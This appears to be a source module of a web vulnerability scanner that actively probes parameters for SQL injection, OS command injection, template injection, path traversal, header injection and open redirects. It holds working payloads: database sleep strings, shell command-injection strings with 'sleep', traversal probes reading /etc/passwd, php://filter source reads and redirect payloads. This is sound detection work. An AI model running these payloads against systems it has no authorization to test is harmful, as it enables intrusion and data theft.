"""Injection checks, run for every place a payload can go.

SQL injection (by error message, by true/false conditions, by delay), OS
command injection, template injection, file reading, header injection, open
redirects, and a hint for unusual errors.

Three rules keep the results trustworthy and the scan short:

* Payloads start from the parameter's own value (id=5 -> 5 AND 1=1), so they
  hit a record that exists.
* One request tests several quoting styles at once where that is possible
  without losing accuracy. An ordinary parameter needs about 13 requests.
* Nothing is reported from a single odd answer: every detector repeats the
  test in a different way first.

The comparisons live in compare.py, reflected XSS in xss.py.
"""

# This module performs active tests. A finding describes an observation that still needs
# human review. It is not a confirmed incident.
import base64
import html
import re
from urllib.parse import urlparse

from . import Check, register
from .compare import REFUSED, delay_confirmed, fill, page_changed, unused_number
from .xss import EVIL, html_capable
from ..util import Prefiltered, rand_token

# -- signatures ---------------------------------------------------------------------
# Messages databases print when a query is broken.
SQL_ERRORS = [
    r"SQL syntax.*MySQL", r"Warning.*\Wmysqli?_", r"valid MySQL result",
    r"MySqlException", r"check the manual that corresponds to your (MySQL|MariaDB)",
    r"MariaDB server version", r"com\.mysql\.jdbc", r"Unknown column '[^']*' in '\w+",
    r"PostgreSQL.*ERROR", r"Warning.*\Wpg_", r"valid PostgreSQL result",
    r"org\.postgresql\.util\.PSQLException", r"PG::\w*Error", r"psycopg2?\.errors",
    r"unterminated quoted (string|identifier) at or near", r"syntax error at or near",
    r"Unterminated string literal started at position",
    r"invalid input syntax for (type )?\w+",
    r"Unclosed quotation mark after the character string",
    r"Incorrect syntax near", r"Conversion failed when converting",
    r"Microsoft SQL (Server|Native Client)", r"ODBC SQL Server Driver",
    r"Microsoft OLE DB Provider for (ODBC Drivers|SQL Server)", r"\[SQL Server\]",
    r"System\.Data\.SqlClient\.SqlException", r"com\.microsoft\.sqlserver\.jdbc",
    r"Syntax error \(missing operator\) in query expression", r"JET Database Engine",
    r"ORA-\d{5}", r"Oracle error",
    r"OracleException", r"Warning.*\Woci_",
    r"sqlite3?\.OperationalError", r"System\.Data\.SQLite\.SQLiteException",
    r"Warning.*\Wsqlite_", r"near \".*\": syntax error", r"SQLite3::\w*Exception",
    r"SQLITE_ERROR", r"SequelizeDatabaseError", r"SQLSTATE\[",
    r"quoted string not properly terminated", r"unrecognized token: \"",
    r"java\.sql\.SQL\w*Exception",          # SQLException, SQLSyntaxErrorException, ...
    r"DB2 SQL error", r"Dynamic SQL Error",
]
# Every SQL_ERRORS pattern contains one of these words, so only pages with one
# of them are searched (33 ms -> 0.5 ms per 48 KiB probe response; same result).
# tests/test_detector_logic.py has a sample message for each pattern.
SQL_ERROR_WORDS = ("sql", "warning", "mariadb", "pg::", "psycopg", "unclosed quotation",
                   "incorrect syntax", "conversion failed", "ole db", "ora-", "oracle",
                   "syntax error", "quoted string", "quoted identifier", "string literal",
                   "input syntax", "unrecognized token", "unknown column", "jet database",
                   "sequelize")
SQL_ERROR_RE = Prefiltered(re.compile("|".join(SQL_ERRORS), re.IGNORECASE), SQL_ERROR_WORDS)
# "This text is not a number": the query itself is intact, the value was only
# refused. Correctly written (parameterised) queries answer like this too.
VALUE_ERROR_RE = Prefiltered(
    re.compile(r"Conversion failed when converting|invalid input syntax for|"
               r"Data type mismatch|operator does not exist|Truncated incorrect", re.I),
    ("conversion failed", "input syntax", "type mismatch", "does not exist", "truncated"))
# What a template engine prints when it cannot read our expression.
TEMPLATE_ERROR_RE = Prefiltered(
    re.compile(r"TemplateSyntaxError|freemarker\.|FreeMarker template error|Twig[\\_]Error|"
               r"SmartyCompilerException|org\.apache\.velocity|mako\.exceptions|Liquid (?:syntax )?"
               r"error|ActionView::Template|Handlebars|TemplateProcessingException", re.I),
    ("templatesyntaxerror", "freemarker", "twig", "smarty", "velocity", "mako.", "liquid",
     "actionview", "handlebars", "templateprocessing"))
# The beginning of /etc/passwd and of win.ini.
LFI_RE = Prefiltered(re.compile(r"root:.*?:0:0:|\[boot loader\]|\[fonts\]|for 16-bit app support",
                                re.I), ("root:", "[boot loader]", "[fonts]", "16-bit app support"))

# -- which parameters deserve the longer tests ----------------------------------------
FILE_PARAM = re.compile(r"(?i)file|path|page|doc|folder|dir|template|include|inc$|load|read|"
                        r"view|show|img|image|style|theme|lang|locale|module|layout|attach|"
                        r"report|^name$|content")
FILE_VALUE = re.compile(r"(?i)[\\/]|\.(?:php\d?|html?|txt|inc|tpl|xml|json|ya?ml|log|conf|ini|csv|"
                        r"pdf|png|jpe?g|gif|svg|css|js|jsp|aspx?)$")
REDIRECT_PARAMS = re.compile(r"(redirect|return|url|next|dest|continue|goto|target|back|"
                             r"forward|callback|location)", re.I)
ORDER_PARAM = re.compile(r"(?i)sort|order|^by$|column|^col$|field|dir$")
NUMBER = re.compile(r"-?\d+(?:\.\d+)?")


def technologies(ctx):
    """Tags such as 'php' or 'iis' found by the tech check (empty = unknown)."""
    with ctx.kb_lock:
        return set(ctx.kb.get("tech", ()))


def runs_windows(ctx):
    """Did the site look like a Windows server? Its shell needs other commands."""
    return bool(technologies(ctx) & {"iis", "aspnet", "windows"})


def may_run_php(ctx, pt):
    """False only when the site clearly runs something else than PHP."""
    if re.search(r"(?i)\.php\d?(?:/|$)", pt.action):
        return True
    known = technologies(ctx)
    return "php" in known or not known & {"iis", "aspnet", "java", "spring", "python", "django",
                                          "express", "nextjs", "nuxt"}


# -- SQL injection ------------------------------------------------------------------------
# HTML-encoded quotes on a page that also contains the words of a message with quotes.
_ESCAPED_QUOTE = Prefiltered(re.compile(r"&(?:quot|#0?39|#x27|#34);", re.I),
                             ("syntax error", "unknown column", "unrecognized token"))


def sql_error(text):
    """(message, broken) for a database error on the page, else None.

    `broken` is True when the query itself was damaged, False when the
    database only disliked the value ("invalid input syntax for integer").
    """
    m = SQL_ERROR_RE.search(text)
    if m is None and _ESCAPED_QUOTE.search(text):
        text = html.unescape(text)          # near &quot;x&quot;: syntax error
        m = SQL_ERROR_RE.search(text)
    if m is None:
        return None
    around = text[max(0, m.start() - 200):m.end() + 200]
    return m.group(0)[:200], VALUE_ERROR_RE.search(around) is None


@register
class ErrorSqli(Check):
    """One request with both quote characters. Only when the page answers with
    a database error, a few more find out what exactly broke the query."""
    name = "sqli-error"
    kind = "point"
    order = 10
    fast = True
    description = "SQL injection shown by a database error message"

    def run(self, ctx, pt, st):
        base = st["base"]
        v = base["value"]
        # The number marks the places where the page only repeats our input.
        mark = unused_number(base["page"].text)
        payload = f"{v}'\"{mark}"
        q = ctx.send(pt, payload)
        if q is None:
            return
        # Shared with the later checks, so they need not ask again.
        st["quote"] = (payload, q)
        st["quote_ignored"] = base["page"].look(q, (mark,))[0]
        if base["sqlerror"]:
            return                          # the page shows SQL errors anyway
        if sql_error(q.text) is None:
            return
        self._explain(ctx, pt, st, v, payload, q)

    def _explain(self, ctx, pt, st, v, payload, q):
        """Prove that the quote ended a string: one breaks, two do not."""
        def ask(suffix):
            """(answer, database error in it) for the normal value followed by `suffix`."""
            r = ctx.send(pt, v + suffix)
            return r, (sql_error(r.text) if r is not None else None)

        def clean(r, err):
            """The query ran: no error, or only a complaint about the value."""
            return r is not None and (err is None or not err[1]) and \
                not (r.status in REFUSED and r.status != st["base"]["status"])

        best = (sql_error(q.text), payload, q)
        for quote in ("'", '"'):
            r1, broke = ask(quote)
            if r1 is None or broke is None or not broke[1]:
                continue
            best = (broke, v + quote, r1)
            r2, err2 = ask(quote * 2)       # a doubled quote is an ordinary character
            if clean(r2, err2):
                return self._report(ctx, pt, st, "high", *best, balanced=(v + quote * 2, r2))
            # a number without quotes: no doubled quote helps, but a condition fits
            if NUMBER.fullmatch(v):
                cond = fill("{v} AND {a}={a}", v, a=unused_number(""))
                r3 = ctx.send(pt, cond)
                if r3 is not None and clean(r3, sql_error(r3.text)):
                    return self._report(ctx, pt, st, "high", *best, balanced=(cond, r3))
        if best[0][1]:
            self._report(ctx, pt, st, "medium", *best)
        else:
            # The value was refused but the query stayed intact.
            ctx.report("error-disclosure", "high", f"database error shown to the visitor: "
                       f"{best[0][0]!r}", pt=pt, payload=best[1], resp=best[2], detail="sql-error")

    @staticmethod
    def _report(ctx, pt, st, confidence, error, payload, resp, balanced=None):
        """With `balanced`, the counter test that works, it is proved. Then no other SQL check has
        to run for this point."""
        st["hits"].add("sqli")
        if balanced is None:
            ctx.report("sqli", confidence, f"SQL error on break: {error[0]!r}", pt=pt,
                       payload=payload, resp=resp)
            return
        st["hits"].add("sqli-proved")
        ctx.report("sqli", confidence, f"SQL error on break; balanced clean: {error[0]!r}",
                   pt=pt, payload=payload, resp=resp, related=[balanced[1]],
                   proof={"breaker": payload, "balancer": balanced[0]})


@register
class BooleanSqli(Check):
    """A condition that is always true must leave the page unchanged; the same
    condition made false must change it - three times, with new numbers."""
    name = "sqli-boolean"
    kind = "point"
    order = 20
    description = "SQL injection shown by true / false conditions"

    @staticmethod
    def templates(pt, v):
        """Conditions for the places a value can have in a query."""
        if NUMBER.fullmatch(v):
            yield "{v} AND {a}={b}"                     # WHERE id = 5
        yield "{v}' AND '{a}'='{b}"                     # WHERE name = 'x'
        yield "{v}%' AND '{a}%'='{b}"                   # WHERE name LIKE '%x%'
        yield '{v}" AND "{a}"="{b}'                     # WHERE name = "x"
        if re.fullmatch(r"\d+(?:\s*,\s*\d+)+", v):
            yield "{v}) AND ({a}={b}"                   # WHERE id IN (1,2,3)
        if ORDER_PARAM.search(pt.target) and re.fullmatch(r"[A-Za-z_][\w.]{0,40}", v):
            # ORDER BY name: a false condition selects two rows, which is an error
            yield "(CASE WHEN ({a}={b}) THEN {v} ELSE 1*(SELECT 1 UNION SELECT 2) END)"

    def run(self, ctx, pt, st):
        base = st["base"]
        page = base["page"]
        if "sqli-proved" in st["hits"] or not page.comparable:
            return
        # Quotes that change nothing at all: the value is ignored or turned
        # into a number before it reaches a query. No condition can matter.
        if st.get("quote_ignored"):
            return
        rounds = self._search(ctx, pt, base)
        # A page can change by itself after we learned it: a clock, a new advert. Look at it
        # once more, and if it did change, give the conditions a second chance.
        if rounds is None and page_changed(ctx, pt, base) and page.comparable:
            rounds = self._search(ctx, pt, base)
        if rounds is None:
            return
        st["hits"].update(("sqli", "sqli-proved"))
        (_, _), (t, f), _ = rounds
        ctx.report("sqli", "high", "boolean differential confirmed with three condition "
                   "pairs (true = baseline, false differs)", pt=pt, payload=t[0],
                   resp=t[1], related=[f[1]],
                   proof={"true": [r[0][0] for r in rounds],
                          "false": [r[1][0] for r in rounds],
                          "baseline": [base["status"], base["len"]],
                          "true_page": [t[1].status, t[1].size],
                          "false_page": [f[1].status, f[1].size]})

    def _search(self, ctx, pt, base):
        """The three true/false pairs of the first condition that fits, or None."""
        for tmpl in self.templates(pt, base["value"]):
            rounds = self._rounds(ctx, pt, base, tmpl)
            if rounds:
                return rounds
        return None

    @staticmethod
    def _rounds(ctx, pt, base, tmpl):
        """Three true/false pairs, or None as soon as one does not fit.

        The second pair is sent in the opposite order, so a page that simply
        alternates between two versions cannot pass."""
        page, rounds = base["page"], []
        for order in ((True, False), (False, True), (True, False)):
            a = unused_number(page.text)
            got = {}
            for truth in order:
                b = a if truth else a + 1 + len(rounds)
                payload = fill(tmpl, base["value"], a=a, b=b)
                r = ctx.send(pt, payload)
                if r is None or (r.status in REFUSED and r.status != base["status"]):
                    return None                 # a firewall or rate limit answered
                normal, view = page.look(r, (a, b))
                if truth and not normal:
                    return None                 # the usual end: "true" changed the page
                got[truth] = (payload, r, normal, view)
            true, false = got[True], got[False]
            if false[2] and (page.digest is None or false[3] == true[3]):
                return None                     # "false" changed nothing
            rounds.append((true, false))
        # On a stable page every "false" answer is the same page as well.
        if page.digest is not None and len({f[3] for _, f in rounds}) > 1:
            return None
        return rounds


@register
class TimeSqli(Check):
    """Blind SQL injection: the page never changes, but the database can be
    told to wait. Each payload fits a number, a '...' and a "..." at once:
    whichever quoting the query uses, exactly one of its parts runs."""
    name = "sqli-time"
    kind = "point"
    order = 30
    timing = True
    description = "SQL injection shown by a database delay"
    ENGINES = (
        ("MySQL", "(SELECT*FROM(SELECT(SLEEP({n})))a)/*'+(SELECT*FROM(SELECT(SLEEP({n})))a)+'\"+"
                  "(SELECT*FROM(SELECT(SLEEP({n})))a)+\"*/"),
        ("PostgreSQL", "(SELECT 0 FROM pg_sleep({n}))/*'||(SELECT '' FROM pg_sleep({n}))||'*/"),
        ("Microsoft SQL Server",
         "{v};DECLARE @x CHAR(9);SET @x={clock};WAITFOR DELAY @x-- ';DECLARE @x CHAR(9);"
         "SET @x={clock};WAITFOR DELAY @x-- "),
        ("Oracle", "(SELECT DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),{n}) FROM DUAL)/*'||"
                   "(SELECT DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),{n}) FROM DUAL)||'*/"),
    )

    def run(self, ctx, pt, st):
        """Try one database after the other until a delay is proved."""
        if "sqli" in st["hits"]:
            return
        for engine, tmpl in self.ENGINES:
            res = delay_confirmed(ctx, pt, st["base"], tmpl, ctx.opts.sleep)
            if res:
                st["hits"].add("sqli")
                resp = res.pop("resp")
                ctx.report("sqli", "high", f"blind SQLi: {engine} SLEEP(N) delay scales with N, "
                           f"fast on SLEEP(0)", pt=pt, payload=res["payload"], resp=resp,
                           proof=res)
                return


# -- OS command injection ---------------------------------------------------------------
@register
class TimeCmdi(Check):
    """The same idea for a shell. The # comments out what follows, so the
    command runs once whether the value stands in '...', "..." or no quotes."""
    name = "cmdi-time"
    kind = "point"
    order = 40
    timing = True
    description = "OS command injection shown by a delay"
    UNIX = ("{v};sleep {n};# ';sleep {n};# \";sleep {n};# ",
            "{v}$(sleep {n})",                          # also inside "...", without ;
            "{v}|sleep {n}|'|sleep {n}|'|\"|sleep {n}|\"")
    WINDOWS = ("{v}&ping -n {n1} 127.0.0.1&\"&ping -n {n1} 127.0.0.1&\"",)

    def run(self, ctx, pt, st):
        """Try the ways to add a command to a command line until a delay is proved."""
        for tmpl in self.WINDOWS if runs_windows(ctx) else self.UNIX:
            res = delay_confirmed(ctx, pt, st["base"], tmpl, ctx.opts.sleep)
            if res:
                st["hits"].add("cmdi")
                resp = res.pop("resp")
                ctx.report("cmdi", "high", f"blind command injection: delay scales on "
                           f"{res['payload']!r}", pt=pt, payload=res["payload"], resp=resp,
                           proof=res)
                return


# -- template injection ---------------------------------------------------------------------
@register
class Ssti(Check):
    """Does the server calculate a multiplication we send? One request holds
    the notation of all common template engines."""
    name = "ssti"
    kind = "point"
    order = 50
    description = "Template expressions evaluated by the server"
    COMMON = ("{{X}}", "${X}", "<%= X %>", "#{X}", "@(X)")
    MORE = ("{X}", "*{X}", "{{=X}}", "[[${X}]]")

    @staticmethod
    def _numbers():
        a, b = unused_number("", 3), unused_number("", 3)
        # engines may print 123456 as 123,456 or 123.456
        result = re.compile(r"(?<!\d)" + re.sub(r"\B(?=(\d{3})+$)", r"[,.\\s\\u00a0]?",
                                                str(a * b)) + r"(?!\d)")
        return f"{a}*{b}", result

    def run(self, ctx, pt, st):
        expr, result = self._numbers()
        # The marker ends in a letter: a digit would merge with the result.
        marker = f"zqx{rand_token(6)}q"
        r = ctx.send(pt, marker + "".join(c.replace("X", expr) for c in self.COMMON))
        if r is None:
            return
        text = r.text
        evaluated = result.search(text) is not None
        # A notation the engine does not know can make the whole page fail.
        failed = TEMPLATE_ERROR_RE.search(text) or (r.status >= 500 > st["base"]["status"])
        if evaluated or failed:
            for form in self.COMMON + (() if evaluated else self.MORE):
                expr, result = self._numbers()          # new numbers: no coincidence
                probe = form.replace("X", expr)
                one = ctx.send(pt, marker + probe)
                if one is not None and result.search(one.text):
                    st["hits"].add("ssti")
                    ctx.report("ssti", "high", f"template expression {probe} was calculated by "
                               f"the server", pt=pt, payload=marker + probe, resp=one)
                    return
        # AngularJS runs {{ }} in the visitor's browser wherever it finds it.
        if "ng-app" in text and f"{marker}{{{{{expr}}}}}" in text and html_capable(r) == "high":
            st["hits"].add("xss")
            ctx.report("xss", "medium", "input is printed inside an AngularJS page with {{ }} "
                       "intact: AngularJS evaluates it in the browser", pt=pt,
                       payload=f"{{{{{expr}}}}}", resp=r, proof={"context": "angularjs"})


# -- reading files --------------------------------------------------------------------------
@register
class Lfi(Check):
    """Path traversal. Every parameter gets one probe; parameters that look
    like file names get the variants for common half-measures as well."""
    name = "lfi"
    kind = "point"
    order = 60
    description = "Path traversal and local file reading"
    UP = "../" * 8

    def probes(self, ctx, pt, v):
        windows = runs_windows(ctx)
        first = self.UP + ("windows/win.ini" if windows else "etc/passwd")
        yield first
        if not (FILE_PARAM.search(pt.target) or FILE_VALUE.search(v)):
            return
        yield "C:\\Windows\\win.ini" if windows else "/etc/passwd"
        yield "....//" * 8 + "etc/passwd"               # filter that removes ../ once
        yield "..%2f" * 8 + "etc%2fpasswd"              # decoded a second time by the app
        folder, _, name = v.rpartition("/")
        if folder:                                      # the path must start as it did
            yield f"{folder}/{self.UP}etc/passwd"
        ending = re.search(r"\.\w{1,5}$", name)
        if ending:                                      # the name must end as it did
            yield f"{self.UP}etc/passwd\x00{ending.group()}"
        if windows or not technologies(ctx) & {"unix", "php"}:
            yield "..\\" * 8 + "windows\\win.ini"

    def run(self, ctx, pt, st):
        base = st["base"]
        if base["lfi"]:
            return                          # the normal page contains such text already
        v = base["value"]
        for i, probe in enumerate(self.probes(ctx, pt, v)):
            r = ctx.send(pt, probe)
            if r is None:
                continue
            m = LFI_RE.search(r.text)
            if m:
                self._report(ctx, pt, st, "path traversal / file read signature returned",
                             probe, r)
                return
            if i == 0 and base["page"].look(r)[0]:
                return                      # a nonsense path changes nothing: ignored
        if FILE_PARAM.search(pt.target) or FILE_VALUE.search(v):
            self._php_source(ctx, pt, st, v)

    def _php_source(self, ctx, pt, st, v):
        """include($_GET["page"]): PHP can be asked for its own source code."""
        if not may_run_php(ctx, pt):
            return
        for res in dict.fromkeys((v, "index.php", "index")):
            probe = f"php://filter/convert.base64-encode/resource={res}"
            r = ctx.send(pt, probe)
            if r is None:
                continue
            for blob in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", r.text[:200000]):
                source = base64.b64decode(blob[:4000 - 4000 % 4] + "===", validate=False)
                if b"<?php" in source or b"<?=" in source:
                    self._report(ctx, pt, st, "php://filter returned base64 PHP source", probe, r)
                    return

    @staticmethod
    def _report(ctx, pt, st, evidence, payload, resp):
        """Note the hit, so that later checks skip this point."""
        st["hits"].add("lfi")
        ctx.report("lfi", "high", evidence, pt=pt, payload=payload, resp=resp)


# -- response headers and redirects --------------------------------------------------------
@register
class Crlf(Check):
    """A line break in the value starts a new response header. Only possible
    when the value is copied into a header, which the XSS check looked at."""
    name = "crlf"
    kind = "point"
    order = 70
    description = "Header injection through line breaks"

    def run(self, ctx, pt, st):
        echoed = st.get("echo_headers")
        if echoed is not None and not echoed and not REDIRECT_PARAMS.search(pt.target):
            return
        marker = "x" + rand_token(10)
        for brk, shown in (("\r\n", "\\r\\n"), ("\n", "\\n")):
            r = ctx.send(pt, f"{st['base']['value']}{brk}X-{marker}: 1")
            if r is None:
                continue
            # the new header may be on the redirect or on the page behind it
            for hop in (*r.hops, r):
                if f"x-{marker}" in {k.lower() for k in hop.headers}:
                    st["hits"].add("crlf")
                    ctx.report("crlf", "high", f"CRLF/header injection confirmed: X-{marker} "
                               f"header injected", pt=pt, resp=hop,
                               payload=f"{st['base']['value']}{shown}X-{marker}: 1")
                    return


# A redirect written into the page: <meta refresh> or location = "...".
_HOST_RE = r"(?:https?:)?[\\/]{2}(?:[\w.-]*\.)?" + re.escape(EVIL)
_CLIENT_REDIRECT = re.compile(
    r"(?i)(?:<meta[^>]+http-equiv=['\"]?refresh[^>]+url=\s*['\"]?" + _HOST_RE
    + r"|(?:window\.|document\.)?location(?:\.href)?\s*=\s*['\"]" + _HOST_RE
    + r"|location\.(?:replace|assign)\(\s*['\"]" + _HOST_RE + r")")


def _offsite(location):
    """Does this Location leave the site for our test host? Browsers read a
    backslash as a slash, so /\\evil.example is another host as well."""
    try:
        host = (urlparse((location or "").strip().replace("\\", "/")).hostname or "").lower()
    except ValueError:
        return False
    return host == EVIL or host.endswith("." + EVIL)


@register
class OpenRedirect(Check):
    """Can the parameter send a visitor to a foreign site?"""
    name = "open-redirect"
    kind = "point"
    order = 80
    fast = True
    description = "Redirects to a foreign site"

    def run(self, ctx, pt, st):
        base = st["base"]
        v = base["value"]
        in_location = "location" in (st.get("echo_headers") or ()) or \
            (len(v) > 1 and v in base["location"])
        if not in_location and not REDIRECT_PARAMS.search(pt.target):
            return
        host = urlparse(pt.action).hostname or ""
        payloads = (f"https://{EVIL}/", f"//{EVIL}/",
                    f"/\\{EVIL}/",                      # passes "must start with /"
                    f"https://{host}.{EVIL}/")          # passes "must start with our host"
        for i, payload in enumerate(payloads):
            r = ctx.send(pt, payload, allow_redirects=False)
            if r is None:
                continue
            if r.is_redirect and _offsite(r.headers.get("Location")):
                evidence = f"off-site redirect: Location: {r.headers.get('Location')}"
            elif r.body and _CLIENT_REDIRECT.search(r.text):
                evidence = f"client-side redirect to {EVIL}"
            else:
                if i == 0 and not in_location and base["page"].look(r)[0]:
                    return                              # the parameter does nothing
                continue
            st["hits"].add("open-redirect")
            ctx.report("open-redirect", "high", evidence, pt=pt, payload=payload, resp=r)
            return


# -- everything unusual ----------------------------------------------------------------------
@register
class Anomaly(Check):
    """No proof of anything, but worth a look by hand: quotes make the page
    fail or change a lot."""
    name = "anomaly"
    kind = "point"
    order = 200
    fast = True
    description = "Unusual answers to a quote character"

    def run(self, ctx, pt, st):
        if "sqli" in st["hits"]:
            return
        base = st["base"]
        payload, q = st.get("quote") or (base["value"] + "'\"", None)
        if q is None:                       # the error check was switched off
            q = ctx.send(pt, payload)
            if q is None:
                return
        # an error page may explain itself with a stack trace
        from .passive import TRACE_RE
        if TRACE_RE.search(q.text) and not TRACE_RE.search(base["page"].text):
            ctx.report("error-disclosure", "high", "a quote character makes the page show a "
                       "stack trace / debug page", pt=pt, payload=payload, resp=q, detail="trace")
        big = abs(q.size - base["len"]) > max(base["tol"], base["len"] * 0.3)
        failed = q.status >= 500 and q.status != base["status"]
        if failed or (big and not base["dynamic"]):
            ctx.report("anomaly", "low", f"status {base['status']}->{q.status}, len "
                       f"{base['len']}->{q.size}", pt=pt, payload=payload, resp=q)
